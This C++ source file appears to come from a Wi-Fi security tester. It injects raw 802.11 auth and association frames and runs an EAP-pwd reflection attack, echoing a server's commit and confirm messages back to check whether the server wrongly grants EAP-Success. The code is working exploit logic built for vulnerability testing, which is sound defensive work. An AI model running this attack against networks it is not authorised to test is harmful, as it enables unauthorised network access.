#include "attacks/enterprise/eap_helper.h"
#include <chrono>
#include <map>
#include <span>
#include <tins/llc.h>
#include <tins/rawpdu.h>
#include "../../../include/net_parser/dot11/dot11_defs.h"
#include "attacks/components/sniffer_helper.h"
#include "attacks/enterprise/eap_defs.h"
#include "attacks/mc_mitm/MonitorSocket.h"
#include "attacks/mc_mitm/wifi_util.h"
#include "attacks/sae_helper.h"
#include "logger/log.h"
namespace wpa3_tester::eap_helper {
using namespace std;
using namespace chrono;
using namespace Tins;
using namespace wpa3_tester::eap;
string extract_identity(span<const uint8_t> payload) {
	// RFC 3748 Sec.5.1: Type-Data starts at EAP_HDR_SIZE+1 (after code+id+len+type)
	constexpr size_t TYPE_DATA_OFF = EAP_HDR_SIZE + 1;
	if(payload.size() < TYPE_DATA_OFF) return "Empty";
	const uint16_t eap_len = (static_cast<uint16_t>(payload[2]) << 8) | payload[3];
	if(eap_len <= TYPE_DATA_OFF || eap_len > payload.size()) return "Empty";
	return { reinterpret_cast<const char *>(payload.data() + TYPE_DATA_OFF),
		static_cast<size_t>(eap_len - TYPE_DATA_OFF) };
}
EAP_Info parse_eap_frame(span<const uint8_t> payload) {
	// RFC 3748 Sec.4: Code(1) + ID(1) + Length(2) [+ Type(1) + Type-Data] for Req/Resp
	// RFC 3748 Sec.4.2-4.3: Success/Failure = Code + ID + Length only (4 bytes, no Type)
	EAP_Info info;
	if(payload.size() < EAP_HDR_SIZE) return info;
	info.code = payload[0];
	if(info.code == CODE_SUCCESS || info.code == CODE_FAILURE) return info;
	if(payload.size() < EAP_HDR_SIZE + 1) return info;
	const auto type = static_cast<EapType>(payload[EAP_HDR_SIZE]);
	info.type_code = static_cast<uint8_t>(type);
	if(type == TYPE_IDENTITY) {
		info.identity = extract_identity(payload);
	} else if(const auto it = eap_type_names.find(type); it != eap_type_names.end()) {
		info.method = string(it->second);
	} else {
		info.method = "Unknown-" + std::to_string(static_cast<uint8_t>(type));
	}
	// RFC 3748 Sec.5.7: Expanded = Type(1)+Vendor-Id(3)+Vendor-Type(4) = 8 bytes after EAP header
	if(type == TYPE_EXPANDED && payload.size() >= EAP_HDR_SIZE + 8) {
		info.method = "Expanded-Method (Vendor: " + std::to_string(payload[EAP_HDR_SIZE + 1]) + ")";
	}
	return info;
}
// EAP-pwd https://datatracker.ietf.org/doc/html/rfc5931
// EAPOL byte layout (after SNAP has been stripped):
//   [0]   EAPOL version
//   [1]   EAPOL type (0x00 = EAP packet)
//   [2-3] body length   (big-endian)
//  EAP-pwd header (3.1)
//   [4]   EAP code
//   (1=Request 2=Response 3=Success 4=Failure - defined by 4.1, 4.2. https://datatracker.ietf.org/doc/html/rfc3748)
//   [5]   EAP identifier - must change on each Request packet
//   [6-7] EAP length    (big-endian, includes code/id/length itself)
//   [8]   EAP type      (1=Identity  52=PWD)
//   [9]   PWD-Exch byte (L(Length included)|M|(more fragments)|opcode) - only when type=52
//   [10+] PWD data (if L bit set: [10-11]=total_length first)
//  Standard EAP-pwd
// +--------+                                     +--------+
// |        |                  EAP-pwd-ID/Request |        |
// |  EAP   |<------------------------------------|  EAP   |
// |  peer  |                                     | server |
// |        | EAP-pwd-ID/Response                 |        |
// |        |------------------------------------>|        |
// |        |                                     |        |
// |        |              EAP-pwd-Commit/Request |        |
// |        |<------------------------------------|        |
// |        |                                     |        |
// |        | EAP-pwd-Commit/Response             |        |
// |        |------------------------------------>|        |
// |        |                                     |        |
// |        |             EAP-pwd-Confirm/Request |        |
// |        |<------------------------------------|        |
// |        |                                     |        |
// |        | EAP-pwd-Confirm/Response            |        |
// |        |------------------------------------>|        |
// |        |                                     |        |
// |        |          EAP-Success                |        |
// |        |<------------------------------------|        |
// +--------+                                     +--------+
//	   Figure 2: A Successful EAP-pwd Exchange
optional<EapPwdFrame> parse_eap_pwd(const frame_raw_t &eapol) {
	if(eapol.size() <= PWD_EXCH_OFF) return nullopt;
	if(eapol[EAPOL_TYPE_OFF] != EAPOL_EAP) return nullopt;
	if(eapol[EAPOL_HDR_SIZE] != CODE_REQUEST) return nullopt;
	if(eapol[EAP_TYPE_OFF] != TYPE_PWD) return nullopt;
	EapPwdFrame f;
	f.eap_id = eapol[EAPOL_HDR_SIZE + 1];
	const uint8_t exch = eapol[PWD_EXCH_OFF];
	f.opcode = static_cast<PwdOpcode>(exch & PWD_OPCODE_MASK);
	const bool L_bit = exch >> PWD_L_BIT & 1;
	const size_t data_start = L_bit ? PWD_DATA_OFF + 2 : PWD_DATA_OFF;
	if(eapol.size() < data_start) return nullopt;
	f.pwd_data.assign(eapol.begin() + static_cast<ptrdiff_t>(data_start), eapol.end());
	return f;
}
bool is_identity_request(const frame_raw_t &eapol, uint8_t &out_eap_id) {
	if(eapol.size() < EAP_TYPE_OFF + 1) return false;
	if(eapol[EAPOL_TYPE_OFF] != EAPOL_EAP) return false;
	if(eapol[EAPOL_HDR_SIZE] != CODE_REQUEST) return false;
	if(eapol[EAP_TYPE_OFF] != TYPE_IDENTITY) return false;
	out_eap_id = eapol[EAPOL_HDR_SIZE + 1];
	return true;
}
bool is_eap_success(const frame_raw_t &eapol) {
	if(eapol.size() < EAPOL_HDR_SIZE + EAP_HDR_SIZE) return false;
	if(eapol[EAPOL_TYPE_OFF] != EAPOL_EAP) return false;
	return eapol[EAPOL_HDR_SIZE] == CODE_SUCCESS;
}
static frame_raw_t build_eapol_eap(const uint8_t eap_id, const vector<uint8_t> &eap_body) {
	// eap_body = everything after code/id/length (type byte onwards)
	const auto eap_len = static_cast<uint16_t>(EAP_HDR_SIZE + eap_body.size());
	const uint16_t eapol_len = eap_len;
	frame_raw_t out;
	out.reserve(EAPOL_HDR_SIZE + eap_len);
	out.push_back(EAPOL_VERSION);
	out.push_back(EAPOL_EAP);
	out.push_back(static_cast<uint8_t>(eapol_len >> 8));
	out.push_back(static_cast<uint8_t>(eapol_len & 0xff));
	out.push_back(CODE_RESPONSE); // EAP response
	out.push_back(eap_id);		  // EAP id
	out.push_back(static_cast<uint8_t>(eap_len >> 8));
	out.push_back(static_cast<uint8_t>(eap_len & 0xff));
	out.insert(out.end(), eap_body.begin(), eap_body.end());
	return out;
}
frame_raw_t build_identity_response(const uint8_t eap_id, const string_view identity) {
	vector<uint8_t> body;
	body.push_back(TYPE_IDENTITY);
	body.insert(body.end(), identity.begin(), identity.end());
	return build_eapol_eap(eap_id, body);
}
frame_raw_t build_pwd_id_response(const EapPwdFrame &request, const string_view peer_identity) {
	// PWD-ID data: Group(2) + RF(1) + PRF(1) + Token(4) + Prep(1) = 9 bytes fixed prefix
	vector<uint8_t> body;
	body.push_back(TYPE_PWD);
	body.push_back(PWD_OPCODE_ID); // PWD-Exch flags (opcode=1, no L/M)
	// echo fixed prefix
	const size_t copy_len = min(PWD_ID_PREFIX, request.pwd_data.size());
	body.insert(body.end(), request.pwd_data.begin(), request.pwd_data.begin() + static_cast<ptrdiff_t>(copy_len));
	// peer identity instead of server identity
	body.insert(body.end(), peer_identity.begin(), peer_identity.end());
	return build_eapol_eap(request.eap_id, body);
}
// shared helper for commit and confirm: both just flip code to Response, keep data.
static frame_raw_t reflect_pwd_frame(const EapPwdFrame &request, const uint8_t opcode) {
	vector<uint8_t> body;
	body.push_back(TYPE_PWD);
	body.push_back(opcode); // same opcode, no L/M bits
	body.insert(body.end(), request.pwd_data.begin(), request.pwd_data.end());
	return build_eapol_eap(request.eap_id, body);
}
frame_raw_t reflect_commit(const EapPwdFrame &request) {
	// group 19 (P-256): scalar(32) + element(64) = 96 bytes - just reflect verbatim
	return reflect_pwd_frame(request, PWD_OPCODE_COMMIT);
}
frame_raw_t reflect_confirm(const EapPwdFrame &request) {
	// group 19: confirm(32) - reflect verbatim
	return reflect_pwd_frame(request, PWD_OPCODE_CONFIRM);
}
bool send_eap_normal_EAP(EAP_Att &eap_att) {
	// EAP-Identity
	uint8_t eap_id = 0;
	const auto eapol = wait_eapol(eap_att, [&](const frame_raw_t &e) { return is_identity_request(e, eap_id); });
	if(!eapol) {
		log(LogLevel::WARNING, "No EAP-Identity request");
		return true;
	}
	log(LogLevel::INFO, "EAP-Identity Request id={}", static_cast<int>(eap_id));
	send_eapol(eap_att, build_identity_response(eap_id, eap_att.identity));
	return false;
}
bool send_eap_normal_EAP_pwd_ID(EAP_Att &eap_att) {
	// PWD-ID
	optional<EapPwdFrame> frame;
	if(!wait_eapol(eap_att, get_frame(frame, PWD_OPCODE_ID))) {
		log(LogLevel::WARNING, "EAP-pwd exchange ended without EAP-Success");
		return true;
	}
	log(LogLevel::INFO, "EAP-PWD-ID Request");
	send_eapol(eap_att, build_pwd_id_response(*frame, eap_att.identity));
	return false;
}
bool eap_pwd_wait_for_success(EAP_Att &eap_att) {
	// wait for EAP-Success after confirm
	const auto eapol = wait_eapol(eap_att, false);
	if(!eapol) {
		log(LogLevel::WARNING, "EAP exchange ended without EAP-Success");
		return false;
	}
	if(eapol->empty()) {
		log(LogLevel::INFO, "[!] EAP-Success received - server is vulnerable to reflection attack!");
		return true;
	}
	log(LogLevel::WARNING, "EAP ended without EAP-Success");
	return false;
}
bool do_auth(EAP_Att &eap_att) {
	Dot11Authentication auth(tins_mac(eap_att.ap_mac), tins_mac(eap_att.att_mac));
	auth.addr3(tins_mac(eap_att.ap_mac));
	auth.auth_algorithm(dot11::AUTH_ALG_OPEN);
	auth.auth_seq_number(dot11::AUTH_SEQ_REQ);
	auth.status_code(dot11::STATUS_SUCCESS);
	const auto deadline = steady_clock::now() + eap_att.timeout;
	while(steady_clock::now() < deadline) {
		if(g_interrupted) throw interrupted_err("do_auth loop");
		RadioTap rt{};
		rt.inner_pdu(auth);
		eap_att.sock.send(rt, eap_att.channel);
		optional<bool> result;
		const auto start_time = steady_clock::now();
		const auto r = components::poll_sniffer<bool>(
			eap_att.sock.get_pcap_handle(), eap_att.timeout, [&](const frame_raw_t &p) -> optional<bool> {
				const auto f = sae_helper::parse_auth_frame(p);
				if(!f || f->addr1 != eap_att.att_mac || f->seq != dot11::AUTH_SEQ_RESP) return nullopt;
				log(LogLevel::DEBUG,
					"Auth response: algo={} seq={} status={}",
					static_cast<int>(f->algorithm),
					static_cast<int>(f->seq),
					static_cast<int>(f->status));
				if(f->status != dot11::STATUS_SUCCESS) {
					log(LogLevel::WARNING, "Auth rejected, status={}", static_cast<int>(f->status));
					result = false;
					return true;
				}
				log(LogLevel::INFO, "802.11 Authentication OK");
				result = true;
				return true;
			});
		eap_att.decrease_timeout(start_time);
		if(holds_alternative<StopReason>(r) && get<StopReason>(r) == StopReason::Interrupted) return false;
		if(result.has_value()) return *result;
	}
	log(LogLevel::WARNING, "Auth timeout");
	return false;
}
bool do_assoc(EAP_Att &eap_att) {
	Dot11AssocRequest assoc(tins_mac(eap_att.ap_mac), tins_mac(eap_att.att_mac));
	assoc.addr3(tins_mac(eap_att.ap_mac));
	assoc.capabilities().ess(true);
	assoc.capabilities().short_preamble(true);
	assoc.capabilities().sst(true);
	assoc.listen_interval(10);
	assoc.add_option({ Dot11::SSID,
		static_cast<uint32_t>(eap_att.ssid.size()),
		reinterpret_cast<const uint8_t *>(eap_att.ssid.data()) });
	static const uint8_t rates[] = { 0x82, 0x84, 0x8b, 0x96, 0x24, 0x30, 0x48, 0x6c };
	assoc.add_option({ Dot11::SUPPORTED_RATES, sizeof(rates), rates });
	// RSN IE for WPA2 / 802.1X (AKM=1, pairwise=CCMP, group=CCMP)
	static const auto rsn_bytes = [] {
		RSNInformation rsn;
		rsn.group_suite(RSNInformation::CCMP);
		rsn.add_pairwise_cypher(RSNInformation::CCMP);
		rsn.add_akm_cypher(RSNInformation::EAP);
		return rsn.serialize();
	}();
	assoc.add_option({ Dot11::RSN, static_cast<uint32_t>(rsn_bytes.size()), rsn_bytes.data() });
	pcap_t *handle = eap_att.sock.get_pcap_handle();
	const auto deadline = steady_clock::now() + eap_att.timeout;
	while(steady_clock::now() < deadline) {
		if(g_interrupted) throw interrupted_err("do_assoc loop");
		eap_att.sock.send(assoc, eap_att.channel);
		optional<bool> result;
		const auto start_time = steady_clock::now();
		const auto r =
			components::poll_sniffer<bool>(handle, eap_att.timeout, [&](const frame_raw_t &p) -> optional<bool> {
				auto [pdu, raw] = MonitorSocket::parse_frame(p);
				if(!pdu) return nullopt;
				const auto *resp = pdu->find_pdu<Dot11AssocResponse>();
				if(!resp || resp->addr1() != tins_mac(eap_att.att_mac)) return nullopt;
				if(resp->status_code() != dot11::STATUS_SUCCESS) {
					log(LogLevel::WARNING, "Assoc rejected, status={}", static_cast<int>(resp->status_code()));
					result = false;
					return true;
				}
				log(LogLevel::INFO, "802.11 Association OK");
				result = true;
				return true;
			});
		eap_att.decrease_timeout(start_time);
		if(holds_alternative<StopReason>(r) && get<StopReason>(r) == StopReason::Interrupted) return false;
		if(result.has_value()) return *result;
		// poll_sniffer timed out -> retransmit
	}
	log(LogLevel::WARNING, "Assoc timeout");
	return false;
}
void send_eapol(const EAP_Att &eap_att, const frame_raw_t &eapol) {
	// SNAP OUI(3) + EtherType(2)
	vector<uint8_t> snap_eapol = { 0x00, 0x00, 0x00, ETHERTYPE_EAPOL_HI, ETHERTYPE_EAPOL_LO };
	snap_eapol.insert(snap_eapol.end(), eapol.begin(), eapol.end());
	LLC llc(0xAA, 0xAA);
	llc.inner_pdu(RawPDU(snap_eapol));
	llc.type(LLC::UNNUMBERED);
	llc.modifier_function(LLC::UI);
	Dot11Data dot11(tins_mac(eap_att.ap_mac), tins_mac(eap_att.att_mac));
	dot11.addr3(tins_mac(eap_att.ap_mac));
	dot11.to_ds(1);
	dot11.from_ds(0);
	dot11.inner_pdu(llc);
	eap_att.sock.send(dot11, eap_att.channel);
}
vector<uint8_t> extract_eapol(const frame_raw_t &p, const MacAddr &our_mac) {
	const uint16_t rt_len = radiotap::get_rt_len(p);
	if(!rt_len) return {};
	if(components::radiotap_bad_fcs(p, rt_len)) return {};
	if(p.size() <= rt_len + 1u) return {};
	const auto *hdr = reinterpret_cast<const dot11::MgmtHdr *>(p.data() + rt_len);
	if(hdr->type() != dot11::TYPE_DATA) return {};
	// addr1 = FC(2) + Duration(2) = offset 4 inside dot11 header
	if(p.size() < rt_len + offsetof(dot11::MgmtHdr, addr2)) return {};
	const MacAddr addr1(p.data() + rt_len + 4);
	if(addr1 != our_mac && !addr1.is_broadcast()) return {};
	const size_t dot11_hdr = hdr->subtype() >= dot11::QOS_DATA ? dot11::QOS_DATA_HDR_SIZE : sizeof(dot11::MgmtHdr);
	// LLC+SNAP: AA AA 03 | OUI(3) | EtherType(2) = 8 bytes total
	const size_t llc_off = rt_len + dot11_hdr;
	if(p.size() < llc_off + LLC_SNAP_SIZE) return {};
	if(p[llc_off] != LLC_SNAP_DSAP || p[llc_off + 1] != LLC_SNAP_DSAP || p[llc_off + 2] != LLC_SNAP_CTRL) return {};
	if(p[llc_off + SNAP_ETYPE_OFF] != ETHERTYPE_EAPOL_HI || p[llc_off + SNAP_ETYPE_OFF + 1] != ETHERTYPE_EAPOL_LO) return {};
	// EAPOL: version(1) + type(1) + length(2) + body; use length field to trim
	const size_t eapol_off = llc_off + LLC_SNAP_SIZE;
	if(p.size() < eapol_off + EAPOL_HDR_SIZE) return {};
	const uint16_t body_len = (static_cast<uint16_t>(p[eapol_off + EAPOL_LEN_OFF]) << 8) | p[eapol_off + EAPOL_LEN_OFF + 1];
	const size_t eapol_end = eapol_off + EAPOL_HDR_SIZE + body_len;
	if(eapol_end > p.size()) return {};
	return { p.begin() + static_cast<ptrdiff_t>(eapol_off), p.begin() + static_cast<ptrdiff_t>(eapol_end) };
}
}
